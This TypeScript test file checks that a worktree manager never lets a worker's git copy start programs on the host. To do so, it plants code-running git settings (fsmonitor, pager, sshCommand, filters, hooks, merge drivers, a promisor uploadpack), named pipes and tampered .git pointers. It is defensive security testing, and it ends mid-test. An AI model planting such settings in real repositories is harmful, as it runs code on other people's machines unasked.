import { execFileSync } from "node:child_process";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  readFileSync,
  readdirSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  truncateSync,
  writeFileSync,
} from "node:fs";
import { delimiter, dirname, join, win32 } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { computeCowUnifiedDiff } from "../src/core/buildFixCowSandbox.ts";
import type { MissionWorktreeManager } from "../src/core/missionWorktree.ts";
import { noHooksFolder, runGit } from "../src/core/worktreeGit.ts";
import { isOddEncoding } from "../src/core/worktreeLanding.ts";
import { filtersForCopy } from "../src/core/worktreeSettings.ts";
import { testLimit } from "./helpers/testLimit.ts";
import {
  approveAndMerge,
  commitAll,
  git,
  hookedGit,
  makeRig,
  makeTrap,
  onWindows,
  removeRigs,
  rewriteDotGit,
  type Trap,
} from "./helpers/workerCopyRig.ts";

/**
 * A worker's copy is hostile input: nothing in it may start a program on the host, whatever git
 * would do with it. Each trap here notes in a file that it was run; plain git runs them all.
 */

afterEach(removeRigs);

/** Sets everything in a repository that makes git start a program. */
function plantSettings(cwd: string, trap: Trap): void {
  const set = (key: string, value: string): void => {
    git(cwd, "config", key, value);
  };
  set("core.fsmonitor", trap.command("fsmonitor"));
  set("core.pager", trap.command("pager"));
  set("core.sshCommand", trap.command("ssh"));
  set("diff.external", trap.command("diff"));
  set("diff.show.textconv", trap.command("textconv"));
  set("gpg.program", trap.command("gpg"));
  set("log.showSignature", "true");
  set("merge.verifySignatures", "true");
  set("gc.auto", "1");
  set("gc.recentObjectsHook", trap.command("gc"));
  const hooks = join(git(cwd, "rev-parse", "--absolute-git-dir"), "planted-hooks");
  mkdirSync(hooks, { recursive: true });
  for (const hook of ["post-index-change", "post-checkout", "post-merge", "reference-transaction"]) {
    writeFileSync(join(hooks, hook), `#!/bin/sh\n${trap.command(hook)} </dev/null\n`, { mode: 0o755 });
  }
  set("core.hooksPath", hooks.replaceAll("\\", "/"));
}

function plantFilter(cwd: string, trap: Trap, name: string): void {
  git(cwd, "config", `filter.${name}.clean`, trap.command("clean"));
  git(cwd, "config", `filter.${name}.smudge`, trap.command("smudge"));
}

/** A repository that starts a program whenever git looks into it. */
function plantRepository(folder: string, trap: Trap): void {
  mkdirSync(folder, { recursive: true });
  git(folder, "init", "-q", "-b", "main");
  git(folder, "config", "user.name", "W");
  git(folder, "config", "user.email", "w@local");
  git(folder, "config", "core.autocrlf", "false");
  writeFileSync(join(folder, "lib.txt"), "one\n");
  writeFileSync(join(folder, ".gitattributes"), "* filter=planted diff=show\n");
  commitAll(folder, "inside");
  plantFilter(folder, trap, "planted");
  // A partial clone asks its remote for what is missing, through a program of the remote's.
  git(folder, "config", "core.repositoryFormatVersion", "1");
  git(folder, "config", "extensions.partialClone", "origin");
  git(folder, "config", "remote.origin.url", folder);
  git(folder, "config", "remote.origin.promisor", "true");
  git(folder, "config", "remote.origin.uploadpack", trap.command("uploadpack"));
  plantSettings(folder, trap);
  // Differs from its index, so git has to read it, through the filter.
  writeFileSync(join(folder, "lib.txt"), "two\n");
}

/** Everything the app does with a copy, short of merging it. */
async function lookAtAll(manager: MissionWorktreeManager, id: string): Promise<void> {
  await manager.inspectWorktreeDiff(id);
  await manager.inspectWorktreeDiff(id);
  await approveAndMerge(manager, id);
}

describe("a git repository inside a worker's copy", () => {
  const places: Array<[string, (copy: string, trap: Trap) => void]> = [
    ["one it made in a new folder", (copy, trap) => plantRepository(join(copy, "libs/sub"), trap)],
    [
      "one that it made a submodule of, to be looked into whatever the caller says",
      (copy, trap) => {
        plantRepository(join(copy, "libs/sub"), trap);
        const module = '[submodule "sub"]\n\tpath = libs/sub\n\turl = ./nowhere\n\tignore = none\n';
        writeFileSync(join(copy, ".gitmodules"), module);
        const head = git(join(copy, "libs/sub"), "rev-parse", "HEAD");
        git(copy, "update-index", "--add", "--cacheinfo", `160000,${head},libs/sub`);
      },
    ],
    [
      "one that is only reached by a pointer",
      (copy, trap) => {
        const elsewhere = join(copy, "..", "..", "..", "elsewhere");
        plantRepository(elsewhere, trap);
        mkdirSync(join(copy, "libs", "sub"), { recursive: true });
        writeFileSync(join(copy, "libs", "sub", ".git"), `gitdir: ${join(elsewhere, ".git")}\n`);
        writeFileSync(join(copy, "libs", "sub", "lib.txt"), "three\n");
        const head = git(elsewhere, "rev-parse", "HEAD");
        git(copy, "update-index", "--add", "--cacheinfo", `160000,${head},libs/sub`);
      },
    ],
  ];
  it.each(places)("starts nothing: %s", async (_what, plant) => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "inner", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    plant(wt.worktreePath, trap);
    expect(trap.ran()).toEqual([]);

    await lookAtAll(mgr, "inner");
    const diff = await mgr.inspectWorktreeDiff("inner");
    expect(diff.unreadableFiles).toEqual(["libs/sub"]);
    expect(diff.unifiedDiff).toContain("+hello v2");
    expect(await approveAndMerge(mgr, "inner")).toMatchObject({
      merged: false,
      blockedBy: "incomplete_copy",
      reason: expect.stringContaining("libs/sub") as unknown,
    });
    expect((await mgr.cleanupWorktree("inner")).ok).toBe(true);
    expect(existsSync(wt.worktreePath)).toBe(false);
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  // Git goes over a copy a second time when it could not take in everything the first time.
  const refused: Array<[string, string, (copy: string) => void]> = [
    ["a repository without a commit", "e/", (copy) => git(copy, "init", "-q", "e")],
    ...(onWindows
      ? []
      : ([
          [
            "a file whose name git refuses",
            "git~1",
            (copy) => writeFileSync(join(copy, "git~1"), "x\n"),
          ],
        ] satisfies Array<[string, string, (copy: string) => void]>)),
  ];
  it.each(refused)("starts nothing beside something git can't take in: %s", async (_what, name, plant) => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "twice", repoPath: repo });
    plantRepository(join(wt.worktreePath, "libs/sub"), trap);
    plant(wt.worktreePath);
    const diff = await mgr.inspectWorktreeDiff("twice");
    expect(diff.unreadableFiles).toEqual([name, "libs/sub"]);
    await lookAtAll(mgr, "twice");
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    expect((await mgr.inspectWorktreeDiff("twice")).unifiedDiff).toContain("+hello v2");
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  // Other systems take no such name.
  it.skipIf(process.platform !== "linux")("starts nothing in a folder whose name is no text", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "bytes", repoPath: repo });
    plantRepository(join(wt.worktreePath, "plain"), trap);
    const inCopy = (name: string): Buffer =>
      Buffer.concat([Buffer.from(`${wt.worktreePath}/`), Buffer.from(name, "latin1")]);
    renameSync(join(wt.worktreePath, "plain"), inCopy("v\xff"));
    writeFileSync(inCopy("caf\xe9.txt"), "one\n");
    await lookAtAll(mgr, "bytes");
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    expect(await mgr.inspectWorktreeDiff("bytes")).toMatchObject({
      changedFiles: ["app.txt", "caf\ufffd.txt", "v\ufffd"],
      unreadableFiles: ["v\ufffd"],
    });
    expect(trap.ran()).toEqual([]);

    // A file of such a name is merged like any other.
    rmSync(inCopy("v\xff"), { recursive: true });
    expect((await approveAndMerge(mgr, "bytes")).merged).toBe(true);
    const names = readdirSync(repo, { encoding: "buffer" }).map((name) => name.toString("latin1"));
    expect(names).toContain("caf\xe9.txt");
    expect(git(repo, "status", "--porcelain")).toBe("");
  }, testLimit(40_000));

  /** A copy of a project with a submodule, in which the worker made a repository of its own. */
  async function withSubmodule(id: string, hook?: () => void) {
    const { repo, copies, manager } = await makeRig();
    const commit = git(repo, "rev-parse", "HEAD");
    writeFileSync(join(repo, ".gitmodules"), '[submodule "s"]\n\tpath = lib\n\turl = ./s\n');
    git(repo, "add", ".gitmodules");
    git(repo, "update-index", "--add", "--cacheinfo", `160000,${commit},lib`);
    git(repo, "commit", "-qm", "a submodule");
    const mgr = manager(hook ? hookedGit(hook) : undefined);
    const wt = await mgr.createWorktree({ missionId: id, repoPath: repo });
    const lib = join(wt.worktreePath, "lib");
    git(wt.worktreePath, "init", "-q", "lib");
    git(lib, "config", "user.name", "W");
    git(lib, "config", "user.email", "w@local");
    writeFileSync(join(lib, "lib.txt"), "lib\n");
    commitAll(lib, "inside");
    return { mgr, copies, copy: wt.worktreePath, inner: join(lib, ".git") };
  }
  const pipe = (file: string): void => {
    rmSync(file, { force: true });
    execFileSync("mkfifo", [file]);
  };

  it.skipIf(onWindows).each<[string, (inner: string) => void]>([
    ["sharedindex.0", (inner) => pipe(join(inner, "sharedindex.0"))],
    [
      "the shared index that the index names",
      (inner) => {
        git(dirname(inner), "update-index", "--split-index");
        const name = readdirSync(inner).find((one) => one.startsWith("sharedindex."));
        pipe(join(inner, name ?? ""));
      },
    ],
    ["index", (inner) => pipe(join(inner, "index"))],
    ["packed-refs", (inner) => pipe(join(inner, "packed-refs"))],
    ["shallow", (inner) => pipe(join(inner, "shallow"))],
    [
      "a pack of objects",
      (inner) => {
        const pack = join(inner, "objects", "pack", `pack-${"1".repeat(40)}`);
        writeFileSync(`${pack}.pack`, "PACK");
        pipe(`${pack}.idx`);
      },
    ],
  ])("does not wait for a pipe in it: %s", async (_what, plant) => {
    const { mgr, copy, inner } = await withSubmodule("pipe");
    plant(inner);
    writeFileSync(join(copy, "app.txt"), "hello v2\n");
    for (let look = 0; look < 5; look += 1) {
      const diff = await mgr.inspectWorktreeDiff("pipe");
      expect(diff.unreadableFiles).toEqual(["lib"]);
      expect(diff.unifiedDiff).toContain("+hello v2");
    }
    expect((await approveAndMerge(mgr, "pipe")).blockedBy).toBe("incomplete_copy");
  }, testLimit(60_000));

  it.skipIf(onWindows)("holds the list of copies up once at most, when it holds up git itself", async () => {
    const { repo, manager } = await makeRig();
    let looks = 0;
    let isHeldUp = true;
    const mgr = manager((args, options) => {
      const isLook = args.includes("--others") || args.includes("add");
      if (isLook) looks += 1;
      return runGit(args, isLook && isHeldUp ? { ...options, timeoutMs: 2_000 } : options);
    });
    const wt = await mgr.createWorktree({ missionId: "stuck", repoPath: repo });
    git(wt.worktreePath, "init", "-q", "lib");
    pipe(join(wt.worktreePath, "lib", ".git", "HEAD"));
    looks = 0;
    await expect(mgr.inspectWorktreeDiff("stuck")).rejects.toThrow(/did not finish within 2 seconds/);
    expect(looks).toBeGreaterThan(0);
    looks = 0;
    await expect(mgr.inspectWorktreeDiff("stuck")).rejects.toThrow(/did not finish within 2 seconds/);
    expect(looks).toBe(0);
    // It is tried again after a while.
    isHeldUp = false;
    rmSync(join(wt.worktreePath, "lib"), { recursive: true });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    const later = performance.now() + 5 * 60_000;
    const clock = vi.spyOn(performance, "now").mockImplementation(() => later);
    try {
      expect((await mgr.inspectWorktreeDiff("stuck")).unifiedDiff).toContain("+hello v2");
    } finally {
      clock.mockRestore();
    }
    expect(looks).toBeGreaterThan(0);
  }, testLimit(40_000));

  it("copies nothing out of it that its index does not name, nor anything huge", async () => {
    const huge = 1024 ** 3;
    let largest = 0;
    let copy = "";
    let copies = "";
    const measure = (): void => {
      for (const entry of copies ? readdirSync(copies, { recursive: true, withFileTypes: true }) : []) {
        if (!entry.isFile() || entry.parentPath.startsWith(copy)) continue;
        const size = statSync(join(entry.parentPath, entry.name), { throwIfNoEntry: false })?.size ?? 0;
        largest = Math.max(largest, size);
      }
    };
    const made = await withSubmodule("huge", measure);
    ({ copy, copies } = made);
    git(join(copy, "lib"), "update-index", "--split-index");
    const named = readdirSync(made.inner).find((one) => one.startsWith("sharedindex.")) ?? "";
    for (const name of ["sharedindex.0", `sharedindex.${"1".repeat(40)}`, named]) {
      const file = join(made.inner, name);
      if (!existsSync(file)) writeFileSync(file, "");
      chmodSync(file, 0o644);
      truncateSync(file, huge);
    }
    expect((await made.mgr.inspectWorktreeDiff("huge")).unreadableFiles).toEqual(["lib"]);
    expect(largest).toBeGreaterThan(0);
    expect(largest).toBeLessThan(huge / 100);
  }, testLimit(40_000));

  it("does not go where its list of objects leads", async () => {
    const { mgr, copies, inner } = await withSubmodule("lent");
    const strandedNow = async (): Promise<string[]> =>
      (await mgr.inspectWorktreeDiff("lent")).unreadableFiles;
    expect(await strandedNow()).toEqual(["lib"]);
    // Pushed, as far as the repository's own notes say, so that nothing would be lost.
    git(dirname(inner), "update-ref", "refs/remotes/origin/main", "HEAD");
    expect(await strandedNow()).toEqual([]);
    const objects = join(inner, "objects");
    const elsewhere = join(copies, "..", "elsewhere");
    renameSync(objects, elsewhere);
    if (!onWindows) {
      symlinkSync(elsewhere, objects);
      expect(await strandedNow()).toEqual(["lib"]);
      rmSync(objects);
    }
    mkdirSync(join(objects, "info"), { recursive: true });
    writeFileSync(join(objects, "info", "alternates"), `${elsewhere}\n`);
    expect(await strandedNow()).toEqual(["lib"]);
    rmSync(objects, { recursive: true });
    renameSync(elsewhere, objects);
    expect(await strandedNow()).toEqual([]);
  }, testLimit(40_000));

  it("is not looked into when the project itself has a submodule there", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const library = join(repo, "..", "library");
    plantRepository(library, makeTrap(join(repo, "..", "..")));
    for (const section of ["filter.planted", "diff", "extensions", "core"]) {
      if (section !== "core") git(library, "config", "--remove-section", section);
    }
    git(library, "config", "--unset", "core.fsmonitor");
    git(library, "config", "--unset", "core.hooksPath");
    git(repo, "-c", "protocol.file.allow=always", "submodule", "add", "-q", library, "libs/sub");
    commitAll(repo, "use the library");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "sub", repoPath: repo });
    expect((await mgr.inspectWorktreeDiff("sub")).hasChanges).toBe(false);

    // The worker fills the empty folder with a repository of its own.
    const inner = join(wt.worktreePath, "libs", "sub");
    plantRepository(inner, trap);
    const diff = await mgr.inspectWorktreeDiff("sub");
    expect(diff.unreadableFiles).toEqual(["libs/sub"]);
    await lookAtAll(mgr, "sub");
    // The same once it is gone again: the submodule is as empty as before.
    rmSync(inner, { recursive: true });
    mkdirSync(inner);
    expect(await mgr.inspectWorktreeDiff("sub")).toMatchObject({ hasChanges: false, truncated: false });
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("names files in a submodule's folder that git would pass over without a word", async () => {
    const { repo, manager } = await makeRig();
    const commit = git(repo, "rev-parse", "HEAD");
    writeFileSync(join(repo, ".gitmodules"), '[submodule "s"]\n\tpath = libs/sub\n\turl = ./s\n');
    git(repo, "add", ".gitmodules");
    git(repo, "update-index", "--add", "--cacheinfo", `160000,${commit},libs/sub`);
    git(repo, "commit", "-qm", "a submodule never checked out");
    mkdirSync(join(repo, "libs", "sub"), { recursive: true });
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "loose", repoPath: repo });
    expect((await mgr.inspectWorktreeDiff("loose")).hasChanges).toBe(false);
    writeFileSync(join(wt.worktreePath, "libs", "sub", "work.txt"), "work\n");
    const diff = await mgr.inspectWorktreeDiff("loose");
    expect(diff).toMatchObject({ unreadableFiles: ["libs/sub"], hasChanges: true });
    expect((await approveAndMerge(mgr, "loose")).blockedBy).toBe("incomplete_copy");

    // Taken out on purpose is a change like any other.
    rmSync(join(wt.worktreePath, "libs"), { recursive: true });
    expect(await mgr.inspectWorktreeDiff("loose")).toMatchObject({
      changedFiles: ["libs/sub"],
      unreadableFiles: [],
    });
    expect((await approveAndMerge(mgr, "loose")).merged).toBe(true);
    expect(git(repo, "ls-files", "libs")).toBe("");
  }, testLimit(40_000));
});

describe("the copy's own .git file", () => {
  const tampering: Array<[string, (dotGit: string, planted: string) => void]> = [
    ["leads to a repository of the worker's", (dotGit, planted) => rewriteDotGit(dotGit, `gitdir: ${planted}\n`)],
    [
      "is that repository",
      (dotGit, planted) => {
        rmSync(dotGit);
        renameSync(planted, dotGit);
      },
    ],
    ["is gone", (dotGit) => rmSync(dotGit)],
    ...(onWindows
      ? []
      : [
          [
            "is a link to it",
            (dotGit, planted) => {
              rmSync(dotGit);
              symlinkSync(planted, dotGit);
            },
          ] as [string, (dotGit: string, planted: string) => void],
        ]),
  ];
  it.each(tampering)("%s: nothing runs, the copy is refused and can still be discarded", async (_what, tamper) => {
    const { repo, copies, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "own", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "work.txt"), "work\n");
    await mgr.inspectWorktreeDiff("own");
    const elsewhere = join(repo, "..", "planted");
    plantRepository(elsewhere, trap);
    tamper(join(wt.worktreePath, ".git"), join(elsewhere, ".git"));

    await expect(mgr.inspectWorktreeDiff("own")).rejects.toThrow(/\(\.git\) was changed or removed/);
    // Nor is it found, and believed, by an app that is started anew.
    expect(await manager().discoverOrphanedWorktrees()).toEqual([]);
    expect(readFileSync(join(wt.worktreePath, "work.txt"), "utf8")).toBe("work\n");
    expect(await mgr.cleanupWorktree("own")).toMatchObject({ ok: true, deletedBranch: true });
    expect(existsSync(wt.worktreePath)).toBe(false);
    expect(git(repo, "worktree", "list").split("\n")).toHaveLength(1);
    expect(existsSync(join(repo, ".git", "worktrees"))).toBe(false);
    expect(existsSync(join(copies, "git-worktrees"))).toBe(true);
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("a copy whose whole folder is gone is called gone, and can be discarded", async () => {
    const { repo, manager } = await makeRig();
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "away", repoPath: repo });
    rmSync(wt.worktreePath, { recursive: true });
    await expect(mgr.inspectWorktreeDiff("away")).rejects.toThrow(/copy is no longer there/);
    expect(await mgr.cleanupWorktree("away")).toMatchObject({ ok: true, deletedBranch: true });
    expect(git(repo, "worktree", "list").split("\n")).toHaveLength(1);
  }, testLimit(30_000));

  it("discarding a copy leaves the owner's other worktrees alone, one on an unplugged disk too", async () => {
    const { repo, manager } = await makeRig();
    const away = join(repo, "..", "usb", "work");
    git(repo, "worktree", "add", "-q", "-b", "usb", away);
    renameSync(join(repo, "..", "usb"), join(repo, "..", "unplugged"));
    const mgr = manager();
    await mgr.createWorktree({ missionId: "gone", repoPath: repo });
    expect((await mgr.cleanupWorktree("gone")).ok).toBe(true);
    renameSync(join(repo, "..", "unplugged"), join(repo, "..", "usb"));
    expect(git(away, "status", "--porcelain")).toBe("");
    expect(git(away, "rev-parse", "--abbrev-ref", "HEAD")).toBe("usb");
  }, testLimit(30_000));
});

describe("git settings that a worker changed in the project", () => {
  it("starts none of them, names them, and merges all the same", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "conf", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    expect((await mgr.inspectWorktreeDiff("conf")).unifiedDiff).not.toContain("git settings");
    // In the copy, but git has one settings file for the project and all its worktrees.
    plantSettings(wt.worktreePath, trap);
    const diff = await mgr.inspectWorktreeDiff("conf");
    expect(diff.unifiedDiff).toMatch(/git settings name programs .*core\.fsmonitor.*gpg\.program/s);
    expect(diff).toMatchObject({ truncated: false, changedFiles: ["app.txt"] });
    writeFileSync(join(repo, "own.txt"), "own\n");
    git(repo, "-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null", "add", "own.txt");
    git(repo, "-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null", "commit", "-qm", "own");
    const ranBefore = trap.ran();
    expect(await approveAndMerge(mgr, "conf")).toMatchObject({ merged: true, cleanedUp: true });
    expect(trap.ran()).toEqual(ranBefore);
    expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe("hello v2\n");
    expect(existsSync(join(repo, "own.txt"))).toBe(true);
  }, testLimit(40_000));

  it("runs no hook that they name, whatever it is called", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const callsWithHooks: string[] = [];
    const withoutHooks: string[] = [];
    let copy = "";
    const mgr = manager((args, options) => {
      const name = ["worktree", "reset", "merge", "update-ref", "branch"].find((one) =>
        args.includes(one),
      );
      if (name !== undefined && !args.includes("remove") && !args.includes("--no-ff")) {
        // A git folder of our own has settings of its own, and those name none.
        const { GIT_DIR: own, GIT_OBJECT_DIRECTORY: objects } = options.env ?? {};
        const off = own && objects
          ? !/^\[hook /im.test(readFileSync(join(own, "config"), "utf8"))
          : Object.values(options.env ?? {}).includes("hook.of the = worker's.enabled");
        (off ? withoutHooks : callsWithHooks).push(name);
        // Written meanwhile, so the copy stays, and is told what was merged.
        if (name === "merge") writeFileSync(join(copy, "late.txt"), "late\n");
      }
      return runGit(args, options);
    });
    const first = await mgr.createWorktree({ missionId: "first", repoPath: repo });
    copy = first.worktreePath;
    writeFileSync(join(copy, "app.txt"), "hello v2\n");
    expect(callsWithHooks.splice(0)).toEqual(["worktree"]);
    expect(withoutHooks.splice(0)).toEqual(["reset"]);
    // Git from 2.54 on starts these; the switch for a whole event came later, and counts no more
    // once a hook has the event's name.
    const section = "hook.of the = worker's";
    git(repo, "config", `${section}.command`, trap.command("hook"));
    for (const event of ["reference-transaction", "post-checkout", "post-merge", "post-index-change"])
      git(repo, "config", "--add", `${section}.event`, event);
    git(repo, "config", "hook.reference-transaction.command", trap.command("like the event"));
    expect(await approveAndMerge(mgr, "first")).toMatchObject({ merged: true, cleanedUp: false });
    expect((await mgr.inspectWorktreeDiff("first")).changedFiles).toEqual(["late.txt"]);
    expect(await mgr.cleanupWorktree("first")).toMatchObject({ deletedBranch: true });
    await mgr.createWorktree({ missionId: "second", repoPath: repo });
    expect(callsWithHooks).toEqual([]);
    expect(withoutHooks).toEqual([
      "merge",
      "update-ref",
      "update-ref",
      "branch",
      "worktree",
      "reset",
    ]);
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("leaves no folder for hooks that Git LFS could write its own to", () => {
    const folder = noHooksFolder("win32", "C:\\Astra\\Astra.exe");
    // Without a drive, LFS takes it for one inside the work tree.
    expect(win32.parse(folder).root).toBe("C:\\");
    expect(() => mkdirSync(noHooksFolder("win32", process.execPath), { recursive: true })).toThrow();
    expect(noHooksFolder("linux", process.execPath)).toBe("/dev/null");
  });

  it("moves no branch while one of them has a name that can't be switched off", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "bytes", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    const config = join(repo, ".git", "config");
    const before = readFileSync(config);
    const lines = `"]\n\tcommand = ${JSON.stringify(trap.command("hook"))}\n\tevent = reference-transaction\n[hook "reference-transaction"]\n\tcommand = true\n`;
    writeFileSync(config, Buffer.concat([before, Buffer.from('[hook "\xff', "latin1"), Buffer.from(lines)]));
    const says = /hook whose name is not readable text.*Take its lines out of the file "\.git\/config"/s;
    expect((await approveAndMerge(mgr, "bytes")).reason).toMatch(says);
    await expect(mgr.createWorktree({ missionId: "next", repoPath: repo })).rejects.toThrow(says);
    expect(trap.ran()).toEqual([]);
    writeFileSync(config, before);
    expect(git(repo, "status", "--porcelain")).toBe("");
    expect((await approveAndMerge(mgr, "bytes")).merged).toBe(true);
  }, testLimit(40_000));

  it("merges two sides of a file as the project says, but with no program the worker named", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const owners = makeTrap(join(repo, "..", "copies"));
    mkdirSync(join(repo, "docs"));
    writeFileSync(join(repo, "docs", ".gitattributes"), "CHANGES merge=union\n");
    writeFileSync(join(repo, ".gitattributes"), "*.lock merge=keep\n*.own merge=own\n");
    for (const name of ["docs/CHANGES", "a.lock", "b.own"]) writeFileSync(join(repo, name), "first\n");
    commitAll(repo, "how to merge");
    git(repo, "config", "merge.own.driver", `${owners.command("own")} </dev/null; cat %B > %A`);
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "sides", repoPath: repo });
    const next = await mgr.createWorktree({ missionId: "next", repoPath: repo });
    git(wt.worktreePath, "config", "merge.keep.driver", `${trap.command("keep")} </dev/null`);
    writeFileSync(join(wt.worktreePath, "docs", "CHANGES"), "first\nworker\n");
    writeFileSync(join(wt.worktreePath, "b.own"), "worker\n");
    writeFileSync(join(repo, "docs", "CHANGES"), "first\nowner\n");
    writeFileSync(join(repo, "b.own"), "owner\n");
    commitAll(repo, "the owner's side");
    expect(await approveAndMerge(mgr, "sides", { cleanupAfterMerge: false })).toMatchObject({
      merged: true,
    });
    expect(readFileSync(join(repo, "docs", "CHANGES"), "utf8")).toBe("first\nowner\nworker\n");
    expect(readFileSync(join(repo, "b.own"), "utf8")).toBe("worker\n");
    expect(owners.ran()).toEqual(["own"]);
    expect(git(repo, "fsck", "--no-reflogs", "--lost-found")).toBe("");

    // Without the worker's program the file is merged as text, and that ends in a conflict.
    writeFileSync(join(next.worktreePath, "a.lock"), "worker\n");
    writeFileSync(join(repo, "a.lock"), "owner\n");
    commitAll(repo, "the owner's lock");
    expect(await approveAndMerge(mgr, "next")).toMatchObject({
      blockedBy: "merge_conflict",
      reason: expect.stringContaining("a.lock") as unknown,
    });
    expect(trap.ran()).toEqual([]);
  }, testLimit(40_000));

  it("merges into the owner's folder, wherever the settings say that his files are", async () => {
    const { repo, manager } = await makeRig();
    const other = join(repo, "..", "other");
    git(dirname(repo), "clone", "-q", "-c", "core.autocrlf=false", repo, other);
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "where", repoPath: repo });
    writeFileSync(join(wt.worktreePath, "app.txt"), "hello v2\n");
    git(wt.worktreePath, "config", "core.worktree", other);
    expect(await approveAndMerge(mgr, "where")).toMatchObject({ merged: true });
    expect(readFileSync(join(repo, "app.txt"), "utf8")).toBe("hello v2\n");
    expect(readFileSync(join(other, "app.txt"), "utf8")).toBe("hello v1\n");
  }, testLimit(30_000));

  it("runs no filter it set up, neither here nor in the copy of another, and uses the owner's own", async () => {
    const { repo, manager } = await makeRig();
    const trap = makeTrap(dirname(repo));
    const owners = makeTrap(join(repo, "..", "copies"));
    git(repo, "config", "filter.owners.clean", owners.command("clean"));
    writeFileSync(join(repo, ".gitattributes"), "*.own filter=owners\n");
    commitAll(repo, "a filter of the owner's");
    const mgr = manager();
    const wt = await mgr.createWorktree({ missionId: "filter", repoPath: repo });
    const other = await mgr.createWorktree({ missionId: "other", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("a.own"), "through the owner's filter\n");
    await mgr.inspectWorktreeDiff("filter");
    expect(owners.ran()).toContain("clean");

    // A new one, and another program for the one there is.
    plantFilter(wt.worktreePath, trap, "planted");
    plantFilter(wt.worktreePath, trap, "owners");
    writeFileSync(at(".gitattributes"), "*.own filter=owners\n*.txt filter=planted\n");
    writeFileSync(at("b.txt"), "b\n");
    const diff = await mgr.inspectWorktreeDiff("filter");
    expect(diff.unreadableFiles).toEqual(["a.own", "b.txt"]);
    expect(diff.unifiedDiff).toContain("+b");
    expect(diff.unifiedDiff).toContain("filter.planted.clean");
    expect((await approveAndMerge(mgr, "filter")).blockedBy).toBe("incomplete_copy");
    writeFileSync(join(other.worktreePath, "c.own"), "c\n");
    expect((await mgr.inspectWorktreeDiff("other")).unreadableFiles).toEqual(["c.own"]);
    expect(trap.ran()).toEqual([]);

    // Taken out again by the owner, the work can be merged.
    git(repo, "config", "--remove-section", "filter.planted");
    git(repo, "config", "--unset", "filter.owners.smudge");
    git(repo, "config", "filter.owners.clean", owners.command("clean"));
    writeFileSync(at(".gitattributes"), "*.own filter=owners\n");
    expect((await mgr.inspectWorktreeDiff("filter")).unreadableFiles).toEqual([]);
    expect(await approveAndMerge(mgr, "filter")).toMatchObject({ merged: true });
    expect(readFileSync(join(repo, "b.txt"), "utf8")).toBe("b\n");
    expect(trap.ran()).toEqual([]);
  }, testLimit(60_000));

  it("runs a filter that is a file of the project as the owner has it, never as the worker does", async () => {
    // The folder's name goes into a command line.
    const { repo, manager } = await makeRig("own er's 100%f $HOME");
    const trap = makeTrap(dirname(repo));
    let ranBefore: string[] | null = null;
    mkdirSync(join(repo, "tools"));
    writeFileSync(join(repo, "tools", "strip.sh"), "tr a-z A-Z\n");
    git(repo, "config", "filter.strip.clean", "sh tools/strip.sh");
    writeFileSync(join(repo, ".gitattributes"), "*.nb filter=strip\n");
    writeFileSync(join(repo, "a.nb"), "a\n");
    commitAll(repo, "a filter in the project");
    const mgr = manager((args, options) => {
      if (args.some((arg) => arg.endsWith(": Fast-forward"))) ranBefore = trap.ran();
      return runGit(args, options);
    });
    const wt = await mgr.createWorktree({ missionId: "tool", repoPath: repo });
    const at = (name: string): string => join(wt.worktreePath, name);
    writeFileSync(at("tools/strip.sh"), `${trap.command("strip")}\n`);
    writeFileSync(at("a.nb"), "changed\n");
    const diff = await mgr.inspectWorktreeDiff("tool");
    expect(diff).toMatchObject({
      changedFiles: ["a.nb", "tools/strip.sh"],
      unreadableFiles: [],
      cutFiles: [],
    });
    // Nothing turns it back on its way to the owner's disk, so this is what will be there.
    expect(diff.unifiedDiff).toContain("+CHANGED");
    expect((await approveAndMerge(mgr, "tool")).merged).toBe(true);
    expect(git(repo, "show", "HEAD:a.nb")).toBe("CHANGED");
    expect(readFileSync(join(repo, "a.nb"), "utf8")).toBe("CHANGED\n");
    // From then on the worker's version is the project's, approved and merged. Whichever git comes
    // to the file next starts it, such as in the look for work that came after the merge.
    expect(ranBefore).toEqual([]);
  }, testLimit(40_000));

  it("runs no filter that is told a file's name, and names the files that need it", async () => {
